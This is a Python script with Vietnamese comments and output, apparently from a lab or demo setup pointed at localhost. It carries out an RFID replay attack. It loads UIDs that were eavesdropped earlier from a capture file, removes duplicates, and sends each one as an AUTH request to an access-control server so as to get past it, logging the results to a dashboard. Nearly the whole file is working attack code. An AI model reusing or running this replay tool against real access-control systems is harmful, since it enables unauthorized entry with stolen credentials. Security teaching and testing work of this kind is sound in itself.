#!/usr/bin/env python3
"""RFID Replay Attack — dùng UID đã bắt được để bypass access control"""

import socket, json, time, requests, os
from colorama import Fore, init
init(autoreset=True)

AC_HOST   = '127.0.0.1'
AC_PORT   = 7001
DASHBOARD = 'http://localhost:8080/api/log'

def log_dashboard(proto, msg, cls):
    try:
        requests.post(DASHBOARD, json={
            't': time.strftime('%H:%M:%S'),
            'proto': proto, 'msg': msg, 'cls': cls
        }, timeout=0.5)
    except:
        pass

CAPTURE_FILE = 'uid_capture.json'

def load_stolen_uids():
    """Đọc và lọc các UID không trùng lặp từ file capture"""
    if not os.path.exists(CAPTURE_FILE):
        print(f"{Fore.RED}[ERROR] Không tìm thấy file {CAPTURE_FILE}. Hãy chạy eavesdropper.py trước!")
        return []
        
    try:
        with open(CAPTURE_FILE, 'r') as f:
            captures = json.load(f)
            
        # Dùng set để loại bỏ các UID trùng lặp trong quá trình nghe lén
        unique_uids = set()
        stolen_list = []
        
        for entry in captures:
            # Chỉ lấy UID của RFID
            if entry.get('proto') == 'RFID':
                uid = entry.get('uid')
                if uid and uid not in unique_uids:
                    unique_uids.add(uid)
                    stolen_list.append((uid, f"Bắt được lúc {entry.get('ts')}"))
                    
        return stolen_list
    except Exception as e:
        print(f"{Fore.RED}[ERROR] Lỗi đọc file json: {e}")
        return []


def replay(uid: str, desc: str):
    print(f'{Fore.RED}[REPLAY] Sending stolen UID: {uid} ({desc})')
    try:
        s = socket.socket()
        s.settimeout(3)
        s.connect((AC_HOST, AC_PORT))
        
        # Gửi payload - AC server bản gốc sẽ bị lừa
        payload = {'cmd':'AUTH','uid':uid,'timestamp':time.time()}
        s.send(json.dumps(payload).encode())
        
        resp = json.loads(s.recv(512).decode())
        s.close()
        
        status = resp.get('status','?')
        owner  = resp.get('owner', resp.get('msg',''))
        color  = Fore.GREEN if status=='GRANTED' else Fore.RED
        print(f'{color}[REPLAY] Result: {status} — {owner}')
        return resp
    except Exception as e:
        print(f'{Fore.RED}[REPLAY] Connection error: {e}')

if __name__ == '__main__':
    print(f'{Fore.RED}=== Chế độ Auto Replay Attack ===')
    
    # Lấy danh sách UID động thay vì dùng list tĩnh
    stolen_uids = load_stolen_uids()
    
    if not stolen_uids:
        print(f'{Fore.YELLOW}[INFO] Không có UID RFID nào để tấn công. Kết thúc.')
    else:
        print(f'{Fore.RED}Tìm thấy {len(stolen_uids)} UID RFID mục tiêu. Bắt đầu tấn công...\n')
        for uid, desc in stolen_uids:
            replay(uid, desc)
            time.sleep(1) # Nghỉ 1 giây giữa các lần bắn request